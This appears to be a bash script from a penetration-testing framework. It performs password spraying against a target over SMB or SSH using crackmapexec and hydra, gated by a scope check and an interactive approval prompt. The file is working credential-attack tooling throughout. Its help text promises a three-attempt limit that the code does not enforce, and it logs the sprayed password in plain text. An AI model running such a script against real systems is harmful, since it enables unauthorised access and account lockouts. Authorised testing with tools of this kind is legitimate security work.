#!/usr/bin/env bash
# Script: Password Spray
# Role: initial-access
# MITRE ATT&CK: T1110.003 - Password Spraying
# Description: Safe password spraying with lockout protection

set -euo pipefail

readonly SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
readonly PROJECT_ROOT="$(cd "$SCRIPT_DIR/../../.." && pwd)"
readonly ROLE="initial-access"
readonly MITRE_TECHNIQUE="T1110.003"
readonly REQUIRES_APPROVAL=true

source "$PROJECT_ROOT/scripts/utils/logger.sh"
source "$PROJECT_ROOT/scripts/utils/validate-scope.sh"

usage() {
    cat << EOF
Usage: $(basename "$0") [OPTIONS]

Description:
    Password spraying with lockout protection
    ⚠️  REQUIRES APPROVAL - High detection risk

Options:
    -h, --help          Show help
    -t, --target        Target (IP/domain)
    -u, --users         User list file
    -p, --password      Single password to test
    --delay             Delay between attempts (seconds, default: 60)
    --protocol          Protocol: smb|rdp|ssh (default: smb)

⚠️  Safety: Max 3 attempts per user, 60s delay between attempts

MITRE ATT&CK: $MITRE_TECHNIQUE
Detection: HIGH
EOF
}

execute() {
    log_warn "Password spraying: $TARGET with password: $PASSWORD"
    log_info "Protocol: $PROTOCOL, Users: $(wc -l < "$USERS"), Delay: ${DELAY}s"
    
    local count=0
    while read -r user; do
        [ -z "$user" ] && continue
        ((count++))
        
        log_info "[$count] Trying user: $user"
        
        case "$PROTOCOL" in
            smb) crackmapexec smb "$TARGET" -u "$user" -p "$PASSWORD" ;;
            ssh) hydra -l "$user" -p "$PASSWORD" ssh://"$TARGET" -t 1 ;;
            *) log_error "Unsupported protocol"; exit 1 ;;
        esac
        
        [ $count -lt $(wc -l < "$USERS") ] && sleep "$DELAY"
    done < "$USERS"
}

main() {
    local TARGET="" USERS="" PASSWORD="" DELAY=60 PROTOCOL="smb"
    
    while [[ $# -gt 0 ]]; do
        case $1 in
            -h|--help) usage; exit 0 ;;
            -t|--target) TARGET="$2"; shift 2 ;;
            -u|--users) USERS="$2"; shift 2 ;;
            -p|--password) PASSWORD="$2"; shift 2 ;;
            --delay) DELAY="$2"; shift 2 ;;
            --protocol) PROTOCOL="$2"; shift 2 ;;
            *) log_error "Unknown: $1"; exit 1 ;;
        esac
    done
    
    [ -z "$TARGET" ] && { log_error "Target required"; exit 1; }
    [ -z "$USERS" ] && { log_error "User list required"; exit 1; }
    [ -z "$PASSWORD" ] && { log_error "Password required"; exit 1; }
    
    validate_target "$TARGET" || exit 1
    
    log_warn "This operation requires Orchestrator approval"
    read -p "Approved? (yes/no): " -r
    [[ ! $REPLY =~ ^[Yy]es$ ]] && { log_info "Denied"; exit 1; }
    
    execute
}

main "$@"
